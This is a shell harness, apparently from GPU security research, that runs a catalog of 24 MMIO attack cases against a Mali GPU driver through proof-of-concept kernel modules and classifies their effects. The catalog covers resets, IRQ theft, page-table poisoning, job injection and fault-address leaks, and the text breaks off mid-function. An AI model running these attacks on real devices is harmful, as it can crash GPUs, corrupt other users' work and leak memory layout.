#!/bin/sh

set -eu

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
KMOD="${SCRIPT_DIR}/kmod-poc/mali_mmio_poc_baseline.ko"
USER_POC="${SCRIPT_DIR}/user-poc/build/mali_user_poc"
KPROBE="${SCRIPT_DIR}/user-poc/kprobe-kmod/mali_softstop_kprobe_baseline.ko"
LOG_DIR="${SCRIPT_DIR}/test_results/$(date +%Y%m%d_%H%M%S)"

MALI_PLATFORM_DRIVER="${MALI_PLATFORM_DRIVER:-/sys/bus/platform/drivers/mali}"
MALI_PLATFORM_DEVICE="${MALI_PLATFORM_DEVICE:-}"
MALI_DEV_ROOT="${MALI_DEV_ROOT:-/dev}"
MALI_COMPAT_NODE="${MALI_DEV_ROOT}/mali0"
P1_FORGED_GPU_ID="${P1_FORGED_GPU_ID:-0x60a00010}"
P24_TARGET_AS="${P24_TARGET_AS:-0}"
MALI_REBIND_TIMEOUT_SECS="${MALI_REBIND_TIMEOUT_SECS:-30}"
CLIENT_STOP_WAIT_SECS="${CLIENT_STOP_WAIT_SECS:-5}"

TARGET_MS=3000
PROCESSES=2
CROSS_AS_PROCESSES="${CROSS_AS_PROCESSES:-4}"
JOB_RESUBMIT_PROCESSES="${JOB_RESUBMIT_PROCESSES:-1}"
CONTEXTS=1
WORK_ITEMS=1
MEMSTRESS_WORK_ITEMS="${MEMSTRESS_WORK_ITEMS:-256}"
MEMSTRESS_BUFFER_MIB="${MEMSTRESS_BUFFER_MIB:-32}"
TARGET_JS=1
WAIT_SECS=2
EARLY_ATTACK_WAIT_SECS=0
LATE_IRQ_WAIT_SECS=4
TIMEOUT_SECS=15
COOLDOWN_SECS=3
RECOVERY_SECS=35
TIMEOUT_RECOVERY_SECS=90
GPU_QUIET_SECS=5
GPU_RECOVERY_WAIT_SECS=45
RECOVERY_PROBE_TARGET_MS=500
RECOVERY_PROBE_TIMEOUT_SECS=20
RECOVERY_PROBE_RETRIES=3
DESTRUCTIVE_AS_COUNT=2
IRQ_STEAL_LOOPS=50000
IRQ_STEAL_DELAY_US=50
MMU_STRESS_LOOPS="${MMU_STRESS_LOOPS:-128}"
MMU_POLL_TIMEOUT_US="${MMU_POLL_TIMEOUT_US:-5000}"
CROSS_AS_DISCOVERY_MS="${CROSS_AS_DISCOVERY_MS:-1000}"
CROSS_AS_DISCOVERY_DELAY_US="${CROSS_AS_DISCOVERY_DELAY_US:-50}"
JOB_RESUBMIT_POLL_TIMEOUT_US="${JOB_RESUBMIT_POLL_TIMEOUT_US:-100000}"
JOB_RESUBMIT_REPLAY_JS="${JOB_RESUBMIT_REPLAY_JS:-2}"
PM_SAMPLE_COUNT="${PM_SAMPLE_COUNT:-3000}"
PM_SAMPLE_DELAY_US="${PM_SAMPLE_DELAY_US:-1000}"
P23_POLL_MS="${P23_POLL_MS:-15000}"
P23_POLL_DELAY_US="${P23_POLL_DELAY_US:-0}"
P23_FAULT_ADDRESS="${P23_FAULT_ADDRESS:-0x00000000dead0000}"
USE_KPROBE=true

_MALI_P1_RESTORE_PENDING=false
_MALI_P1_DEVICE=""
_KMOD_RECOVERY_FAILED=false
_CLIENT_RECOVERY_FAILED=false
_PLATFORM_TRANSITION_STUCK=false
_run_stuck_pid=""
_DMESG_CAPTURE_RUN_ID="${LOG_DIR##*/}-$$"
_DMESG_CAPTURE_SEQ=0
_DMESG_CAPTURE_MARKER=""
_DMESG_CAPTURE_MARKED=false
CASE_SELECTOR=""
SELECTED_ATTACKS_FILE=""
RUN_ATTACKS_FILE=""
_CLEANUP_ARMED=false

ATTACKS_FILE=$(mktemp /tmp/attacks.XXXXXX)
cat > "${ATTACKS_FILE}" <<ATEOF
1|cap_spoof|Global-Probe|0|0|Forge probe-time GPU_ID helper return values to the benchmark value 0x60a00010
2|gpu_fingerprint|Global-Probe|0|0|Read the full GPU feature, presence, thread-limit, coherency, and implemented job-slot topology
3|l2_config_tamper|Global-Probe|0|0|Apply the strongest defined L2 read/write outstanding-request limit, verify readback, hold it during memory traffic, then restore it
4|shader_ready_read|Global-Runtime|0|0|Sample READY, PWRTRANS, and PWRACTIVE registers throughout an in-flight victim window
5|hard_reset|Global-Runtime|0|0|Read GPU_STATUS and issue GPU_COMMAND=HARD_RESET while victim work is in flight
6|soft_reset|Global-Runtime|0|0|Read GPU_STATUS and issue GPU_COMMAND=SOFT_RESET while victim work is in flight
7|clear_irq|Global-Runtime|0|0|Poll and clear GPU, JOB, and EVENT IRQs for 50000 iterations at 50 us intervals
8|irq_ack_theft|Global-Runtime|0|0|Poll and acknowledge GPU, JOB, and EVENT IRQs before driver handling for 50000 iterations at 50 us intervals
9|mask_irq|Global-Runtime|0|0|Snapshot GPU, JOB, and EVENT IRQ_MASK, hold all three at zero during the victim window, then restore and verify them
10|clear_mask_irq|Global-Runtime|0|0|Poll for a pending GPU, JOB, or EVENT IRQ, clear it, hold all three IRQ masks at zero during the victim window, then restore and verify them
11|irq_ack_mask|Global-Runtime|0|0|Wait for and acknowledge a pending GPU, JOB, or EVENT IRQ, then snapshot, zero, hold, restore, and verify all three IRQ masks
12|cross_as_tlb_inv|Shared-Command|0|0|Discover two live victim AS slots and complete the supported LOCK plus FLUSH_MEM sequence on both
13|hard_stop|Shared-Command|0|${TARGET_JS}|Read JS1_STATUS and issue JS1_COMMAND=HARD_STOP
14|job_inject|Shared-Command|0|${TARGET_JS}|Set JS1_HEAD_NEXT to the GPU MMIO aperture physical base and issue JS1_COMMAND_NEXT=START
15|job_resubmit|Shared-Command|0|${TARGET_JS}|Copy a live JS1 compute job to idle JS2, start both slots concurrently, and detect duplicate execution with a non-idempotent victim counter
16|tlb_overload|Shared-Config|0|${TARGET_JS}|Resolve the live JS head and AS, then repeatedly lock and flush its covering 1 TiB range
17|as_lockaddr_poison|Shared-Config|0|0|Write the maximum 256 TiB LOCKADDR encoding to AS0-1 and issue LOCK
18|transtab_zero|Shared-Config|0|0|Set AS0-1 TRANSTAB to zero and issue AS_COMMAND=UPDATE
19|transtab_poison|Shared-Config|0|0|Set AS0-1 TRANSTAB to 0xdead0000 and issue AS_COMMAND=UPDATE
20|transtab_toctou|Shared-Config|0|${TARGET_JS}|Near the enqueue window, overwrite JS1_HEAD_NEXT with 0xdead0000 without issuing a job command
21|affinity_hijack|Shared-Config|0|${TARGET_JS}|Zero JS1_AFFINITY_NEXT and issue JS1_COMMAND_NEXT=START only when HEAD_NEXT is nonzero
22|concurrent_tjob|Shared-Config|0|${TARGET_JS}|Set AS0-1 TRANSTAB to 0xdead0000 and issue UPDATE, then immediately issue JS1_COMMAND=START without waiting
23|va_disclosure|Shared-Status|0|0|Pre-arm a fault-register poller, access a controlled unmapped GPU VA, and capture the resulting nonzero status/address pair
24|as_status_busy|Shared-Status|0|0|Forge driver-visible AS0_STATUS return values by setting AS_ACTIVE
ATEOF

RUN_ATTACKS_FILE="${ATTACKS_FILE}"

usage() {
    cat <<EOF
Usage: $(basename "$0") [-c <mode|name> | --case <mode|name>]

Run all MMIO attack cases by default, or select exactly one case by its
numeric mode or exact catalog name.

Options:
  -c, --case <mode|name>  Run one case, for example 15 or job_resubmit
  -h, --help              Show this help
EOF
}

parse_args() {
    while [ "$#" -gt 0 ]; do
        case "$1" in
            -c|--case)
                if [ "$#" -lt 2 ] || [ -z "$2" ]; then
                    printf 'ERROR: %s requires a mode number or case name\n' "$1" >&2
                    usage >&2
                    return 2
                fi
                if [ -n "${CASE_SELECTOR}" ]; then
                    printf 'ERROR: --case may be specified only once\n' >&2
                    usage >&2
                    return 2
                fi
                CASE_SELECTOR="$2"
                shift 2
                ;;
            --case=*)
                if [ -n "${CASE_SELECTOR}" ]; then
                    printf 'ERROR: --case may be specified only once\n' >&2
                    usage >&2
                    return 2
                fi
                CASE_SELECTOR=${1#--case=}
                if [ -z "${CASE_SELECTOR}" ]; then
                    printf 'ERROR: --case requires a mode number or case name\n' >&2
                    usage >&2
                    return 2
                fi
                shift
                ;;
            -h|--help)
                usage
                return 1
                ;;
            *)
                printf 'ERROR: unknown option: %s\n' "$1" >&2
                usage >&2
                return 2
                ;;
        esac
    done

    return 0
}

select_attack_case() {
    RUN_ATTACKS_FILE="${ATTACKS_FILE}"
    [ -n "${CASE_SELECTOR}" ] || return 0

    if ! SELECTED_ATTACKS_FILE=$(mktemp /tmp/attacks.selected.XXXXXX); then
        printf 'ERROR: unable to create the selected-case catalog\n' >&2
        return 2
    fi
    if ! awk -F'|' -v selector="${CASE_SELECTOR}" \
        '$1 == selector || $2 == selector { print }' \
        "${ATTACKS_FILE}" > "${SELECTED_ATTACKS_FILE}"; then
        printf 'ERROR: unable to filter the attack catalog\n' >&2
        return 2
    fi

    _sac_count=$(wc -l < "${SELECTED_ATTACKS_FILE}")
    if [ "${_sac_count}" -ne 1 ]; then
        printf 'ERROR: unknown attack case: %s\n' "${CASE_SELECTOR}" >&2
        printf 'Use a mode number from 1 to 24 or an exact case name.\n' >&2
        return 2
    fi

    RUN_ATTACKS_FILE="${SELECTED_ATTACKS_FILE}"
    return 0
}

log() {
    printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*" | tee -a "${LOG_DIR}/test.log"
}

banner() {
    _line="============================================================"
    printf '\n%s\n%s\n%s\n' "${_line}" "$1" "${_line}" | tee -a "${LOG_DIR}/test.log"
}

begin_dmesg_capture() {
    _bdc_scope="$1"

    _DMESG_CAPTURE_SEQ=$((_DMESG_CAPTURE_SEQ + 1))
    _DMESG_CAPTURE_MARKER="mmio_test_boundary:run=${_DMESG_CAPTURE_RUN_ID}:seq=${_DMESG_CAPTURE_SEQ}:scope=${_bdc_scope}"
    _DMESG_CAPTURE_MARKED=false

    if { printf '%s\n' "${_DMESG_CAPTURE_MARKER}" > /dev/kmsg; } 2>/dev/null; then
        _DMESG_CAPTURE_MARKED=true
    fi
}

cleanup_kmod() {
    rmmod mali_mmio_poc_baseline 2>/dev/null || true
}

cleanup_kprobe() {
    if [ "${USE_KPROBE}" = "true" ]; then
        rmmod mali_softstop_kprobe_baseline 2>/dev/null || true
    fi
}

cleanup_all() {
    _ca_rc=0

    if ! stop_user_poc_processes; then
        _ca_rc=1
    fi
    if [ "${_MALI_P1_RESTORE_PENDING}" = "true" ]; then
        if ! restore_mali_clean_binding; then
            _ca_rc=1
        fi
    fi
    cleanup_kmod
    if grep -q '^mali_mmio_poc_baseline ' /proc/modules 2>/dev/null; then
        _ca_rc=1
    fi
    cleanup_kprobe
    if grep -q '^mali_softstop_kprobe_baseline ' /proc/modules 2>/dev/null; then
        _ca_rc=1
    fi

    return "${_ca_rc}"
}

cleanup_on_exit() {
    if [ "${_CLEANUP_ARMED}" = "true" ]; then
        cleanup_all || true
    fi
    [ -z "${SELECTED_ATTACKS_FILE}" ] || rm -f "${SELECTED_ATTACKS_FILE}"
    [ -z "${ATTACKS_FILE}" ] || rm -f "${ATTACKS_FILE}"
}

trap 'cleanup_on_exit' EXIT

reap_killed_pid_bounded() {
    _rkpb_pid="$1"
    _rkpb_elapsed=0

    while [ "${_rkpb_elapsed}" -lt "${CLIENT_STOP_WAIT_SECS}" ]; do
        if ! kill -0 "${_rkpb_pid}" 2>/dev/null; then
            set +e
            wait "${_rkpb_pid}" 2>/dev/null
            set -e
            return 0
        fi

        _rkpb_state=$(awk '{ print $3 }' "/proc/${_rkpb_pid}/stat" \
            2>/dev/null || true)
        if [ "${_rkpb_state}" = "Z" ]; then
            set +e
            wait "${_rkpb_pid}" 2>/dev/null
            set -e
            return 0
        fi

        sleep 1
        _rkpb_elapsed=$((_rkpb_elapsed + 1))
    done

    return 1
}

run_with_timeout() {
    _rwt_secs="$1"
    _rwt_log="$2"
    shift 2
    _run_stuck_pid=""
    "$@" > "${_rwt_log}" 2>&1 &
    _rwt_pid=$!
    _rwt_elapsed=0
    while [ "${_rwt_elapsed}" -lt "${_rwt_secs}" ]; do
        if ! kill -0 "${_rwt_pid}" 2>/dev/null; then
            set +e
            wait "${_rwt_pid}" 2>/dev/null
            _run_rc=$?
            set -e
            return 0
        fi
        sleep 1
        _rwt_elapsed=$((_rwt_elapsed + 1))
    done
    set +e
    kill -9 "${_rwt_pid}" 2>/dev/null
    set -e
    if ! reap_killed_pid_bounded "${_rwt_pid}"; then
        _run_stuck_pid="${_rwt_pid}"
    fi
    _run_rc=124
    return 0
}

start_background() {
    _bg_log="$1"
    shift
    "$@" > "${_bg_log}" 2>&1 &
    _bg_pid=$!
}

wait_with_timeout() {
    _wwt_secs="$1"
    _wwt_pid="$2"
    _run_stuck_pid=""
    _wwt_elapsed=0
    while [ "${_wwt_elapsed}" -lt "${_wwt_secs}" ]; do
        if ! kill -0 "${_wwt_pid}" 2>/dev/null; then
            set +e
            wait "${_wwt_pid}" 2>/dev/null
            _run_rc=$?
            set -e
            return 0
        fi
        sleep 1
        _wwt_elapsed=$((_wwt_elapsed + 1))
    done
    set +e
    kill -9 "${_wwt_pid}" 2>/dev/null
    set -e
    if ! reap_killed_pid_bounded "${_wwt_pid}"; then
        _run_stuck_pid="${_wwt_pid}"
    fi
    _run_rc=124
    return 0
}

stop_user_poc_processes() {
    _supp_elapsed=0

    pkill -TERM -x mali_user_poc 2>/dev/null || true
    sleep 0.5
    pkill -KILL -x mali_user_poc 2>/dev/null || true

    while pgrep -x mali_user_poc >/dev/null 2>&1 &&
          [ "${_supp_elapsed}" -lt "${CLIENT_STOP_WAIT_SECS}" ]; do
        sleep 1
        _supp_elapsed=$((_supp_elapsed + 1))
    done

    ! pgrep -x mali_user_poc >/dev/null 2>&1
}

find_mali_platform_device() {
    if [ -n "${MALI_PLATFORM_DEVICE}" ]; then
        printf '%s\n' "${MALI_PLATFORM_DEVICE##*/}"
        return 0
    fi

    for _fmpd_path in "${MALI_PLATFORM_DRIVER}"/*; do
        [ -L "${_fmpd_path}" ] || continue
        _fmpd_name=${_fmpd_path##*/}
        case "${_fmpd_name}" in
            module)
                continue
                ;;
        esac
        printf '%s\n' "${_fmpd_name}"
        return 0
    done

    return 1
}

mali_platform_transition() {
    _mpt_action="$1"
    _mpt_device="$2"
    _mpt_log="$3"
    _mpt_attr="${MALI_PLATFORM_DRIVER}/${_mpt_action}"
    _mpt_stuck_pid=""

    if [ ! -w "${_mpt_attr}" ]; then
        printf 'platform driver attribute is not writable: %s\n' \
            "${_mpt_attr}" > "${_mpt_log}"
        _mpt_rc=126
        return 0
    fi

    # shellcheck disable=SC2016
    run_with_timeout "${MALI_REBIND_TIMEOUT_SECS}" "${_mpt_log}" \
        sh -c 'printf "%s" "$1" > "$2"' sh "${_mpt_device}" "${_mpt_attr}"
    _mpt_rc=${_run_rc}
    _mpt_stuck_pid="${_run_stuck_pid}"
    if [ -n "${_mpt_stuck_pid}" ]; then
        _PLATFORM_TRANSITION_STUCK=true
        printf 'platform %s task remains stuck: pid=%s\n' \
            "${_mpt_action}" "${_mpt_stuck_pid}" >> "${_mpt_log}"
    fi
    return 0
}

wait_for_mali_binding() {
    _wfmb_device="$1"
    _wfmb_expected="$2"
    _wfmb_elapsed=0

    while [ "${_wfmb_elapsed}" -lt "${MALI_REBIND_TIMEOUT_SECS}" ]; do
        if [ "${_wfmb_expected}" = "bound" ] &&
           [ -e "${MALI_PLATFORM_DRIVER}/${_wfmb_device}" ]; then
            return 0
        fi
        if [ "${_wfmb_expected}" = "unbound" ] &&
           [ ! -e "${MALI_PLATFORM_DRIVER}/${_wfmb_device}" ]; then
            return 0
        fi
        sleep 1
        _wfmb_elapsed=$((_wfmb_elapsed + 1))
    done

    return 1
}

find_mali_device_node() {
    for _fmdn_path in "${MALI_DEV_ROOT}"/mali[0-9]*; do
        [ -c "${_fmdn_path}" ] || continue
        [ -L "${_fmdn_path}" ] && continue
        printf '%s\n' "${_fmdn_path}"
        return 0
    done

    return 1
}

ensure_mali_compat_node() {
    _emcn_real=$(find_mali_device_node 2>/dev/null || true)
    [ -n "${_emcn_real}" ] || return 1

    if [ "${_emcn_real}" = "${MALI_COMPAT_NODE}" ]; then
        return 0
    fi

    if [ -L "${MALI_COMPAT_NODE}" ]; then
        _emcn_old=$(readlink "${MALI_COMPAT_NODE}" 2>/dev/null || true)
        if [ "${_emcn_old}" = "${_emcn_real}" ] &&
           [ -c "${MALI_COMPAT_NODE}" ]; then
            return 0
        fi
        case "${_emcn_old}" in
            "${MALI_DEV_ROOT}"/mali[0-9]*|mali[0-9]*)
                unlink "${MALI_COMPAT_NODE}" || return 1
                ;;
            *)
                log "ERROR: refusing to replace unrelated symlink ${MALI_COMPAT_NODE} -> ${_emcn_old}"
                return 1
                ;;
        esac
    elif [ -e "${MALI_COMPAT_NODE}" ]; then
        [ -c "${MALI_COMPAT_NODE}" ] && return 0
        log "ERROR: ${MALI_COMPAT_NODE} exists but is not a Mali character device"
        return 1
    fi

    if ! ln -s "${_emcn_real}" "${MALI_COMPAT_NODE}"; then
        log "ERROR: unable to link ${MALI_COMPAT_NODE} to ${_emcn_real}"
        return 1
    fi
    if [ ! -c "${MALI_COMPAT_NODE}" ]; then
        log "ERROR: compatibility node ${MALI_COMPAT_NODE} is not usable"
        return 1
    fi

    log "Mali compatibility node: ${MALI_COMPAT_NODE} -> ${_emcn_real}"
    return 0
}

wait_for_mali_node() {
    _wfmn_elapsed=0

    while [ "${_wfmn_elapsed}" -lt "${MALI_REBIND_TIMEOUT_SECS}" ]; do
        ensure_mali_compat_node && return 0
        sleep 1
        _wfmn_elapsed=$((_wfmn_elapsed + 1))
    done

    return 1
}

capture_mali_gpuinfo() {
    _cmg_device="$1"
    _cmg_output="$2"
    _cmg_path="${MALI_PLATFORM_DRIVER}/${_cmg_device}/gpuinfo"

    if [ -r "${_cmg_path}" ]; then
        cat "${_cmg_path}" > "${_cmg_output}" 2>/dev/null ||
            printf '(gpuinfo read failed)\n' > "${_cmg_output}"
    else
        printf '(gpuinfo unavailable)\n' > "${_cmg_output}"
    fi
}

restore_mali_clean_binding() {
    [ "${_MALI_P1_RESTORE_PENDING}" = "true" ] || return 0
    [ -n "${_MALI_P1_DEVICE}" ] || return 1

    log "Restoring a clean Mali binding for ${_MALI_P1_DEVICE}..."

    if [ "${_PLATFORM_TRANSITION_STUCK}" = "true" ]; then
        log "ERROR: a prior platform bind/unbind task remains stuck; clean rebind is unsafe"
        cleanup_kmod
        return 1
    fi

    if [ -e "${MALI_PLATFORM_DRIVER}/${_MALI_P1_DEVICE}" ]; then
        mali_platform_transition unbind "${_MALI_P1_DEVICE}" \
            "${LOG_DIR}/p1_restore_unbind.log"
        if [ -n "${_mpt_stuck_pid}" ]; then
            log "ERROR: P1 recovery unbind task remains stuck: pid=${_mpt_stuck_pid}"
            cleanup_kmod
            return 1
        fi
        if [ "${_mpt_rc}" -ne 0 ]; then
            log "WARNING: first clean-up unbind failed: rc=${_mpt_rc}"
        fi
    fi

    cleanup_kmod
    if grep -q '^mali_mmio_poc_baseline ' /proc/modules 2>/dev/null; then
        log "ERROR: MMIO PoC module is still loaded during P1 recovery"
        return 1
    fi

    if [ -e "${MALI_PLATFORM_DRIVER}/${_MALI_P1_DEVICE}" ]; then
        mali_platform_transition unbind "${_MALI_P1_DEVICE}" \
            "${LOG_DIR}/p1_restore_unbind_retry.log"
        if [ -n "${_mpt_stuck_pid}" ]; then
            log "ERROR: P1 recovery retry remains stuck: pid=${_mpt_stuck_pid}"
            return 1
        fi
        if [ "${_mpt_rc}" -ne 0 ]; then
            log "ERROR: unable to detach the P1-poisoned Mali binding: rc=${_mpt_rc}"
            return 1
        fi
    fi

    if ! wait_for_mali_binding "${_MALI_P1_DEVICE}" unbound; then
        log "ERROR: Mali device remained bound during P1 recovery"
        return 1
    fi

    mali_platform_transition bind "${_MALI_P1_DEVICE}" \
        "${LOG_DIR}/p1_restore_bind.log"
    if [ -n "${_mpt_stuck_pid}" ]; then
        log "ERROR: clean Mali bind task remains stuck: pid=${_mpt_stuck_pid}"
        return 1
    fi
    if [ "${_mpt_rc}" -ne 0 ]; then
        log "ERROR: clean Mali rebind failed: rc=${_mpt_rc}"
        return 1
    fi
    if ! wait_for_mali_binding "${_MALI_P1_DEVICE}" bound ||
       ! wait_for_mali_node; then
        log "ERROR: clean Mali rebind did not expose a usable Mali device node"
        return 1
    fi

    _MALI_P1_RESTORE_PENDING=false
    log "Clean Mali binding restored"
    return 0
}

opencl_success_seen() {
    _osl_log="$1"

    [ -f "${_osl_log}" ] || return 1
    grep -Eq '^\[check:opencl\.process_complete\] ok( |$)|^\[check:opencl\.complete\] .* ok( |$)|^OpenCL result: .* status=ok( |$)' \
        "${_osl_log}" 2>/dev/null
}

opencl_failure_seen() {
    _ofl_log="$1"

    [ -f "${_ofl_log}" ] || return 1
	grep -Eq '^\[check:opencl\.(process_complete|complete|finish|readback|verify|process_exit|process_child_exit|process_barrier_ready|process_barrier_start|process_attack_window|attack_window)\] failed:' \
        "${_ofl_log}" 2>/dev/null
}

capture_dmesg_delta() {
    _cdd_marker="$1"
    _cdd_marked="$2"
    _cdd_full_log="$3"
    _cdd_delta_log="$4"

    dmesg > "${_cdd_full_log}" 2>/dev/null || : > "${_cdd_full_log}"

    if [ "${_cdd_marked}" != "true" ]; then
        : > "${_cdd_delta_log}"
        log "WARNING: /dev/kmsg boundary injection is unavailable; refusing an unbounded dmesg classification"
        return 1
    fi

    if awk -v marker="${_cdd_marker}" '
        index($0, marker) { found = 1; next }
        found { print }
        END { if (!found) exit 1 }
    ' "${_cdd_full_log}" > "${_cdd_delta_log}"; then
        return 0
    fi

    : > "${_cdd_delta_log}"
    log "WARNING: dmesg capture boundary was evicted; refusing stale full-ring fallback (${_cdd_marker})"
    return 1
}

extract_max_elapsed() {
    _eme_log="$1"
    _eme_value=""

    [ -f "${_eme_log}" ] || return 1
    _eme_value=$(sed -n 's/.*max_elapsed=\([0-9][0-9.]*\)s.*/\1/p' "${_eme_log}" 2>/dev/null | sort -n | tail -n 1)
    [ -n "${_eme_value}" ] || return 1
    printf '%ss' "${_eme_value}"
}

classify_attack_result() {
    _car_mode="$1"
    _car_outcome="$2"
    _car_kernel_effect="$3"
    _car_attack_log="$4"
	_car_raw_log="${5:-}"
	_car_user_log="${6:-}"
    _car_result="NOT_CONFIRMED"

    if [ "${_car_kernel_effect}" = "NO_LIVE_VICTIM" ]; then
        _car_result="NO_LIVE_VICTIM"
    elif [ "${_car_kernel_effect}" = "KMOD_FAILED" ]; then
		if [ "${_car_mode}" -eq 12 ] &&
		   grep -q 'attack_mmu_cross_as_precondition.*completed=0' "${_car_attack_log}" 2>/dev/null; then
			_car_result="MMU_PRECONDITION_MISSED"
		else
			_car_result="KMOD_FAILED"
		fi
	elif [ "${_car_mode}" -eq 15 ] && [ -n "${_car_user_log}" ] &&
	     grep -q '^\[check:opencl\.replay_detected\]' "${_car_user_log}" 2>/dev/null; then
		_car_result="JOB_REPLAY_CONFIRMED"
    elif [ "${_car_outcome}" = "USER_FAILED" ] ||
         [ "${_car_outcome}" = "DOS_TIMEOUT" ] ||
         [ "${_car_outcome}" = "SILENT_CORRUPTION" ]; then
        _car_result="VICTIM_IMPACT_CONFIRMED"
    elif [ "${_car_kernel_effect}" = "ATTACK_EXECUTED" ] ||
        [ "${_car_kernel_effect}" = "CRITICAL_FAULT" ]; then
        case "${_car_mode}" in
            23)
		        if grep -Eq 'check:attack_va_captured .*FAULTSTATUS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]* .*FAULTADDRESS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_car_attack_log}" 2>/dev/null; then
                    _car_result="LEAK_CONFIRMED"
                else
		            _car_result="FAULT_WINDOW_MISSED"
                fi
                ;;
            2)
		        if grep -Eq 'attack_fingerprint_complete.*GPU_ID=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_car_attack_log}" 2>/dev/null &&
		           grep -Eq 'attack_fingerprint_complete.*JS_PRESENT=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_car_attack_log}" 2>/dev/null; then
		            _car_result="LEAK_CONFIRMED"
		        else
		            _car_result="FINGERPRINT_INCOMPLETE"
		        fi
                ;;
	            4)
		        if grep -Eq 'attack_pm_sample_summary.*(READY_SEEN|PWRTRANS_SEEN|PWRACTIVE_SEEN)=[^ ]*[1-9a-fA-F]' "${_car_attack_log}" 2>/dev/null; then
                    _car_result="LEAK_CONFIRMED"
                else
		            _car_result="PM_ACTIVITY_NOT_OBSERVED"
                fi
                ;;
	            3)
		        if grep -q 'attack_l2_config_readback.*changed=1.*matched=1' "${_car_attack_log}" 2>/dev/null &&
		           grep -q 'attack_l2_config_restore.*matched=1' "${_car_attack_log}" 2>/dev/null; then
		            _car_result="MMIO_WRITE_RESTORED"
		        else
		            _car_result="MMIO_WRITE_UNVERIFIED"
		        fi
                ;;
	            7|8)
                if grep -Eq 'seen GPU=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*|JOB=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*|EVENT=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_car_attack_log}" 2>/dev/null; then
                    _car_result="IRQ_STEAL_CONFIRMED"
                else
                    _car_result="IRQ_WINDOW_MISSED"
	                fi
	                ;;
	            9|10|11)
	                if grep -q 'attack_irq_mask_readback.*matched=1' "${_car_attack_log}" 2>/dev/null &&
	                   grep -q 'attack_irq_mask_restore.*matched=1' "${_car_attack_log}" 2>/dev/null &&
	                   { [ "${_car_mode}" -ne 11 ] || grep -Eq 'attack_irq_acknowledged.*(GPU|JOB|EVENT)=0x[0-9a-fA-F]*[1-9a-fA-F]' "${_car_attack_log}" 2>/dev/null; }; then
	                    _car_result="MMIO_WRITE_RESTORED"
	                else
	                    _car_result="MMIO_WRITE_UNVERIFIED"
	                fi
	                ;;
		    12)
		        if grep -Eq 'attack_mmu_cross_as_confirmed.*mode=12.*active_as=[2-9][0-9]*.*requested_as=[2-9][0-9]*.*completed=[1-9][0-9]*.*expected=[1-9][0-9]*.*timeouts=0' "${_car_attack_log}" 2>/dev/null ||
		           { [ -n "${_car_raw_log}" ] && grep -Eq 'attack_mmu_cross_as_confirmed.*mode=12.*active_as=[2-9][0-9]*.*requested_as=[2-9][0-9]*.*completed=[1-9][0-9]*.*expected=[1-9][0-9]*.*timeouts=0' "${_car_raw_log}" 2>/dev/null; }; then
		            _car_result="MMU_COMMAND_CONFIRMED"
		        else
		            _car_result="MMU_SEQUENCE_UNCONFIRMED"
		        fi
		        ;;
		    15)
		        if grep -q 'attack_resubmit_head_readback.*matched=1' "${_car_attack_log}" 2>/dev/null &&
		           grep -q 'attack_resubmit_cross_slot.*concurrent=1.*irq_isolated=1.*descriptor_writeback_disabled=1' "${_car_attack_log}" 2>/dev/null &&
		           grep -q 'attack_resubmit_command_issued' "${_car_attack_log}" 2>/dev/null; then
		            _car_result="JOB_REPLAY_COMMAND_ISSUED"
		        else
		            _car_result="JOB_REPLAY_UNCONFIRMED"
		        fi
		        ;;
			    16)
			        if grep -Eq 'attack_mmu_sequence_confirmed.*mode=16.*completed=[1-9][0-9]*' "${_car_attack_log}" 2>/dev/null ||
			           { [ -n "${_car_raw_log}" ] && grep -Eq 'attack_mmu_sequence_confirmed.*mode=16.*completed=[1-9][0-9]*' "${_car_raw_log}" 2>/dev/null; }; then
			            _car_result="MMU_COMMAND_CONFIRMED"
			        else
			            _car_result="MMU_SEQUENCE_UNCONFIRMED"
			        fi
			        ;;
		    17)
		        _car_result="MMU_COMMAND_CONFIRMED"
                ;;
            *)
                _car_result="ATTACK_CONFIRMED"
                ;;
        esac
    fi

    printf '%s\n' "${_car_result}"
}

mode_wait_secs() {
    _mws_mode="$1"

    case "${_mws_mode}" in
	        12|14|15|20|21|22)
            printf '%s\n' "${EARLY_ATTACK_WAIT_SECS}"
            ;;
	        7|8|10|11)
            printf '%s\n' "${LATE_IRQ_WAIT_SECS}"
            ;;
        *)
            printf '%s\n' "${WAIT_SECS}"
            ;;
    esac
}

wait_gpu_recovery_quiet() {
    _wgr_prev=$(dmesg 2>/dev/null | wc -l | tr -d ' ' || echo 0)
    _wgr_quiet=0
    _wgr_elapsed=0
    _wgr_reported=false

    while [ "${_wgr_elapsed}" -lt "${GPU_RECOVERY_WAIT_SECS}" ]; do
        sleep 1
        _wgr_elapsed=$((_wgr_elapsed + 1))
        _wgr_now=$(dmesg 2>/dev/null | wc -l | tr -d ' ' || echo 0)

        if [ "${_wgr_now}" -gt "${_wgr_prev}" ]; then
            _wgr_from=$((_wgr_prev + 1))
            if dmesg 2>/dev/null | sed -n "${_wgr_from},\$p" | grep -Eq 'JS: Job Hard-Stopped|soft-reset|Resetting GPU|Reset complete|GPU fault|Unhandled Page fault'; then
                _wgr_quiet=0
                if [ "${_wgr_reported}" != "true" ]; then
                    log "Detected GPU reset/fault tail; waiting for a quiet recovery window..."
                    _wgr_reported=true
                fi
            else
                _wgr_quiet=$((_wgr_quiet + 1))
            fi
            _wgr_prev="${_wgr_now}"
        else
            _wgr_quiet=$((_wgr_quiet + 1))
        fi

        if [ "${_wgr_quiet}" -ge "${GPU_QUIET_SECS}" ]; then
            if [ "${_wgr_reported}" = "true" ]; then
                log "GPU recovery window has been quiet for ${GPU_QUIET_SECS}s"
            fi
            return 0
        fi
    done

    log "WARNING: GPU recovery wait reached ${GPU_RECOVERY_WAIT_SECS}s; continuing"
    return 0
}

_recovery_probe_id=0
run_recovery_probe() {
    _rrp_reason="$1"
    _rrp_attempt=1
    _recovery_probe_id=$((_recovery_probe_id + 1))
    _rrp_dir="${LOG_DIR}/recovery_probe_${_recovery_probe_id}"

    mkdir -p "${_rrp_dir}"
